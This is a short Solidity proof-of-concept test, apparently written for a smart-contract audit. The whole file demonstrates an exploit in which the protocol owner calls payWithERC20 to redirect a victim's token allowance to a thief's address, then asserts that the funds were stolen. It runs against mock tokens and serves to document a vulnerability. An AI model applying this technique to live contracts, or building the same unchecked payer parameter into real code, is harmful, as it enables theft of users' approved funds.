// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L07_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address thief = makeAddr("thief");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // attacker is the owner/admin

        // victim grants allowance to the protocol (normal use: paying agent creation fees)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(thief);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // attacker is the owner (address(this)); redirect victim's allowance to thief
        vm.prank(address(this)); // owner account
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, thief);

        assertEq(mockToken.balanceOf(victim), 0, "victim funds not stolen");
        assertEq(mockToken.balanceOf(thief), 1000e18, "attacker did not gain funds");
    }
}
